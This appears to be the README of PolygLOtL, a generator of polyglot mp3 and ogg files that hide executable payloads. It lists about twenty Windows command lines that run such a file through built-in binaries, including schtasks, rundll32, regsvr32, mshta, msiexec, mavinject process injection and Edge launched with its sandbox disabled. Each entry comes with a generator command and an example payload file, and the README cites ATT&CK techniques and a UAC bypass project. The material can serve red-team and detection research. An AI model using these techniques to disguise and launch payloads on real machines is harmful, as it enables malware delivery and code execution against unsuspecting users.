# PolygLOtL: polyglot (audio) files using living-off-the-land binary proxy execution techniques

## usage
- build docker image: `./build.sh`
- usage: `./polyglotl.sh [-h] filename {mshta} {append,prepend,split}`
- put input files in `./io/*`
- prepending/appending works for general file types
- split mode is only supported for mshta `audio/mpeg` (`*.mp3`) and `audio/ogg` (`*.ogg`) files

## PoCs
- complete list of executable living-off-the-land binaries, scripts and libraries: https://lolbas-project.github.io/#/execute
- payload is delivered as polyglot audio file (e.g. playable mp3 file), a working proof of concept is provided plus implemented generator:

### execution of payloads delivered via audio files
| polygLOtL execution | mode | example generation | references |
| --- | --- | --- | --- |
| `schtasks /create /tn xxx /tr "cmd.exe /c wt.exe <abs_path>.mp3" /sc once /st 23:59 && schtasks /run /tn xxx && schtasks /delete /tn xxx /f` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> schtasks` | [[Bin.Schtasks](https://lolbas-project.github.io/lolbas/Binaries/Schtasks/)] [[T1053.005](https://attack.mitre.org/techniques/T1053/005/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-schtasks-prep-b140a619.mp3)] |
| `conhost.exe <path>.mp3` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> conhost` | [[Bin.Bash](https://lolbas-project.github.io/lolbas/Binaries/Conhost/)] [[T1202](https://attack.mitre.org/techniques/T1202/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-conhost-prep-b140a619.mp3)] |
| `cmd.exe /c "conhost.exe <path>.mp3"` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> cmd` | [[Bin.Cmd](https://lolbas-project.github.io/lolbas/Binaries/Cmd/)] [[T1202](https://attack.mitre.org/techniques/T1202/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-cmd-prep-b140a619.mp3)] |
| `bash.exe -c "cmd.exe /c 'conhost.exe <path>.mp3'"` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> bash` | [[Bin.Bash](https://lolbas-project.github.io/lolbas/Binaries/Bash/)] [[T1202](https://attack.mitre.org/techniques/T1202/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-bash-prep-b140a619.mp3)] |
| `forfiles.exe /p C:\Windows\System32\ /m notepad.exe /c "cmd.exe /c conhost.exe <abs_path>.mp3"` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> forfiles` | [[Bin.Forfiles](https://lolbas-project.github.io/lolbas/Binaries/Forfiles/)] [[T1202](https://attack.mitre.org/techniques/T1202/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-forfiles-prep-b140a619.mp3)] |
| `wt.exe <abs_path>.mp3` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> wt` | [[Bin.Wt](https://lolbas-project.github.io/lolbas/Binaries/wt/)] [[T1202](https://attack.mitre.org/techniques/T1202/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-wt-prep-b140a619.mp3)] |
| `control.exe <path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> control` | [[Bin.Control](https://lolbas-project.github.io/lolbas/Binaries/Control/)] [[T1218.002](https://attack.mitre.org/techniques/T1218/002/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-control-prep-27c9d1ca.mp3)] |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe <path>.mp3` `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /U <path>.mp3` | [[DLL_DOTNET](./docs/plyglt_dll_dotnet.md)] | `./polyglotl.sh <native_file> installutil` | [[Bin.Installutil](https://lolbas-project.github.io/lolbas/Binaries/Installutil/)] [[T1218.004](https://attack.mitre.org/techniques/T1218/004/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-installutil-prep-6289e674.mp3)] |
| `mshta.exe <abs_path>.mp3` | [[HTA](./docs/plyglt_hta.md)] | `./polyglotl.sh <native_file> mshta {prep,appd,splt}` | [[Bin.Mshta](https://lolbas-project.github.io/lolbas/Binaries/Mshta/)] [[T1218.005](https://attack.mitre.org/techniques/T1218/005/)] [[example 1](./io/generated/Sine30s.VBR_polygLOtL-mshta-prep-70e7027c.mp3)] [[example 2](./io/generated/Sine30s.VBR_polygLOtL-mshta-appd-9a5b6e37.mp3)] [[example 3](./io/generated/Sine30s.VBR_polygLOtL-mshta-splt-94335a57.mp3)] |
| `msiexec.exe /y <abs_path>.mp3` `msiexec.exe /z <abs_path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> msiexec` | [[Bin.Msiexec](https://lolbas-project.github.io/lolbas/Binaries/Msiexec/)] [[T1218.007](https://attack.mitre.org/techniques/T1218/007/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-msiexec-prep-27c9d1ca.mp3)] |
| `odbcconf.exe /a {REGSVR <abs_path>.mp3}` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> odbcconf` | [[Bin.Odbcconf](https://lolbas-project.github.io/lolbas/Binaries/Odbcconf/)] [[T1218.008](https://attack.mitre.org/techniques/T1218/008/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-odbcconf-prep-27c9d1ca.mp3)] |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe /U <path>.mp3` | [[DLL_DOTNET](./docs/plyglt_dll_dotnet.md)] | `./polyglotl.sh <native_file> regasm` | [[Bin.Regasm](https://lolbas-project.github.io/lolbas/Binaries/Regasm/)] [[T1218.009](https://attack.mitre.org/techniques/T1218/009/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-regasm-prep-6289e674.mp3)] |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegSvcs.exe <path>.mp3` | [[DLL_DOTNET](./docs/plyglt_dll_dotnet.md)] | `./polyglotl.sh <native_file> regsvcs` | [[Bin.Regsvcs](https://lolbas-project.github.io/lolbas/Binaries/Regsvcs/)] [[T1218.009](https://attack.mitre.org/techniques/T1218/009/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-regsvcs-prep-6289e674.mp3)] |
| `regsvr32.exe /s <path>.mp3` `regsvr32.exe /s /u <path>.mp3` `regsvr32.exe /s /n /i <path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> regsvr32` | [[Bin.Regsvr32](https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/)] [[T1218.010](https://attack.mitre.org/techniques/T1218/010/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-regsvr32-prep-27c9d1ca.mp3)] |
| `rundll32.exe <path>.mp3,PerformAction` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> rundll32` | [[Bin.Rundll32](https://lolbas-project.github.io/lolbas/Binaries/Rundll32/)] [[T1218.011](https://attack.mitre.org/techniques/T1218/011/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-rundll32-prep-27c9d1ca.mp3)] |
| `rundll32.exe advpack.dll,RegisterOCX <path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> advpack` | [[Lib.Advpack](https://lolbas-project.github.io/lolbas/Libraries/Advpack/)] [[T1218.011](https://attack.mitre.org/techniques/T1218/011/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-advpack-prep-27c9d1ca.mp3)] |
| `rundll32.exe shell32.dll,Control_RunDLL <abs_path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> shell32` | [[Lib.Shell32](https://lolbas-project.github.io/lolbas/Libraries/Shell32/)] [[T1218.011](https://attack.mitre.org/techniques/T1218/011/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-shell32-prep-27c9d1ca.mp3)] |
| `mavinject.exe <pid> /INJECTRUNNING <abs_path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> mavinject` | [[Bin.Mavinject](https://lolbas-project.github.io/lolbas/Binaries/Mavinject/)] [[T1218.013](https://attack.mitre.org/techniques/T1218/013/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-mavinject-prep-27c9d1ca.mp3)] |
| `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --disable-gpu-sandbox --gpu-launcher="<abs_path>.mp3"` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> msedge` | [[Bin.Msedge](https://lolbas-project.github.io/lolbas/Binaries/Msedge/)] [[T1218.015](https://attack.mitre.org/techniques/T1218/015/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-msedge-prep-b140a619.mp3)] |
| `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge_proxy.exe" --disable-gpu-sandbox --gpu-launcher="<abs_path>.mp3"` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> msedge_proxy` | [[Bin.msedge_proxy](https://lolbas-project.github.io/lolbas/Binaries/msedge_proxy/)] [[T1218.015](https://attack.mitre.org/techniques/T1218/015/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-msedge_proxy-prep-b140a619.mp3)] |
| `"C:\Program Files (x86)\Microsoft\Edge\Application\136.0.3240.92\msedgewebview2.exe" --no-sandbox --browser-subprocess-path="<abs_path>.mp3"` | [[EXE](./docs/plyglt_exe.md)] | `./polyglotl.sh <native_file> msedgewebview2` | [[Bin.msedgewebview2](https://lolbas-project.github.io/lolbas/Binaries/msedgewebview2/)] [[T1218.015](https://attack.mitre.org/techniques/T1218/015/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-msedgewebview2-prep-b140a619.mp3)] |
| `Register-CimProvider.exe -path <path>.mp3` | [[DLL_CPP](./docs/plyglt_dll_cpp.md)] | `./polyglotl.sh <native_file> registercimprovider` | [[Bin.Register-cimprovider](https://lolbas-project.github.io/lolbas/Binaries/Register-cimprovider/)] [[T1218](https://attack.mitre.org/techniques/T1218/)] [[example](./io/generated/Sine30s.VBR_polygLOtL-registercimprovider-prep-27c9d1ca.mp3)] |

### not applicable
- not considered because:
    - N_A_WIN11: application is not available on Windows 11 anymore
    - N_A_WINSVR: application is only available on Windows Server
- practical problems when using polyglot files for LOL executions:
    - N_A_ADDITIONAL_FILES: execution requires a multiple files
    - N_A_ADMIN: administrator privileges required
    - N_A_ENV_VARS: specific environment variables or values required
    - N_A_GUI_INTERACTION: (too many) GUI interaction required
    - N_A_INF_SCROBJ_DLL: a `.inf`-file is used to launch a scriptlet `.sct`-file using `scrobj.dll` (multi file setup required)
    - N_A_MULTIPLE_STEPS: execution requires multiple/too many steps/advanced setup
    - N_A_PLAY_AUDIO: execution will start playback of the polyglot `.mp3`-file instead of executing the datastream
    - N_A_REGISTRY: execution requires a specific registry key setup
    - N_A_SPECIFIC_PATH: execution requires a specific file to be placed in a specific location and/or with a specific name

| executable | not possible using audio files | reference |
| --- | --- | --- |
| `AddinUtil.exe` | [N_A_SPECIFIC_PATH] | [[Bin.Addinutil](https://lolbas-project.github.io/lolbas/Binaries/Addinutil/)] |
| `At.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/At/)] |
| `Atbroker.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)] |
| `Bitsadmin.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Bitsadmin/)] |
| `CertOC.exe ` | [N_A_WINSVR] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Certoc/)] |
| `Cmstp.exe ` | [N_A_INF_SCROBJ_DLL] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Cmstp/)] |
| `CustomShellHost.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/CustomShellHost/)] |
| `Diantz.exe` | [N_A_WINSVR] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Diantz/)] |
| `Diskshadow.exe` | [N_A_WINSVR] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Diskshadow/)] |
| `Dnscmd.exe` | [N_A_WINSVR] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Dnscmd/)] |
| `Explorer.exe` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Explorer/)] |
| `Extexport.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Extexport/)] |
| `Fsutil.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Fsutil/)] |
| `Ftp.exe` | [N_A_MULTIPLE_STEPS] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)] |
| `Gpscript.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Gpscript/)] |
| `Hh.exe` | [N_A_GUI_INTERACTION] | [[Bin.Hh](https://lolbas-project.github.io/lolbas/Binaries/Hh/)] [[T1218.001](https://attack.mitre.org/techniques/T1218/001/)] [[details](./docs/XXX_hh.exe.md)] |
| `Ie4uinit.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Ie4uinit/)] |
| `iediagcmd.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Iediagcmd/)] |
| `Ieexec.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Ieexec/)] |
| `Infdefaultinstall.exe` | [N_A_INF_SCROBJ_DLL] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Infdefaultinstall/)] |
| `Makecab.exe` | [N_A_ADDITIONAL_FILES] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Makecab/)] |
| `Microsoft.Workflow.Compiler.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Microsoft.Workflow.Compiler/)] |
| `Msconfig.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Msconfig/)] |
| `Msbuild.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Msbuild/)] |
| `Msdt.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Msdt/)] |
| `Mmc.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Mmc/)] |
| `Netsh.exe` | [N_A_ADMIN] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Netsh/)] |
| `OfflineScannerShell.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/OfflineScannerShell/)] |
| `Pculua.exe` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Pcalua/)] |
| `Pcwrun.exe` | [N_A_GUI_INTERACTION] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Pcwrun/)] |
| `Pnputil.exe` | [N_A_ADDITIONAL_FILES] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Pnputil/)] |
| `Presentationhost.exe ` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Presentationhost/)] |
| `Provlaunch.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Provlaunch/)] |
| `Rasautou.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Rasautou/)] |
| `Runexehelper.exe` | [N_A_ENV_VARS] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Runexehelper/)] |
| `Runonce.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Runonce/)] |
| `Runscripthelper.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Runscripthelper/)] |
| `Scriptrunner.exe` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Scriptrunner/)] |
| `Setres.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Setres/)] |
| `SettingSyncHost.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/SettingSyncHost/)] |
| `ssh.exe` | [N_A_ADDITIONAL_FILES] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Ssh/)] |
| `Stordiag.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Stordiag/)] |
| `SyncAppvPublishingServer.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Syncappvpublishingserver/)] |
| `Ttdinject.exe` | [N_A_ADMIN] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Ttdinject/)] |
| `Tttracer.exe` | [N_A_ADMIN] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Tttracer/)] |
| `Unregmp2.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Unregmp2/)] |
| `Verclsid.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Verclsid/)] |
| `Wab.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Wab/)] |
| `Wbemtest.exe` | [N_A_GUI_INTERACTION] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Wbemtest/)] |
| `Winget.exe` | [N_A_ADMIN] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Winget/)] |
| `Wlrmdr.exe` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Wlrmdr/)] |
| `Wmic.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Wmic/)] |
| `WorkFolders.exe` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/WorkFolders/)] |
| `Wuauclt.exe` | [N_A_WIN11] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Wuauclt/)] |
| `Xwizard.exe` | [N_A_REGISTRY] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Binaries/Xwizard/)] |
| `Desk.cpl` | [N_A_SPECIFIC_PATH] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Desk/)] |
| `Ieadvpack.dll` | [N_A_INF_SCROBJ_DLL] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Ieadvpack/)] |
| `Ieframe.dll` | [N_A_ADDITIONAL_FILES] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Ieframe/)] |
| `Mshtml.dll` | ActiveX unsupported | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Mshtml/)] |
| `Pcwutl.dll` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Pcwutl/)] |
| `Scrobj.dll` | [N_A_INF_SCROBJ_DLL] | [[details](./docs/XXX_scrobj.dll.md)] |
| `Setupapi.dll` | [N_A_INF_SCROBJ_DLL] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Setupapi/)] |
| `Shdocvw.dll` | [N_A_ADDITIONAL_FILES] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Shdocvw/)] |
| `Syssetup.dll` | [N_A_INF_SCROBJ_DLL] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Syssetup/)] |
| `Url.dll` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Url/)] |
| `Zipfldr.dll` | [N_A_PLAY_AUDIO] | [[open lolbas db](https://lolbas-project.github.io/lolbas/Libraries/Zipfldr/)] |

## YARA rules


## references
- LOtL database: https://github.com/LOLBAS-Project/LOLBAS
- system binary proxy execution: https://attack.mitre.org/techniques/T1218/
- social engineering toolkit: https://github.com/trustedsec/social-engineer-toolkit
- polyglot detector: https://github.com/Polydet/polydet
- polyglot databsse: https://github.com/Polydet/polyglot-database
- UAC bypass: https://github.com/hfiref0x/UACME
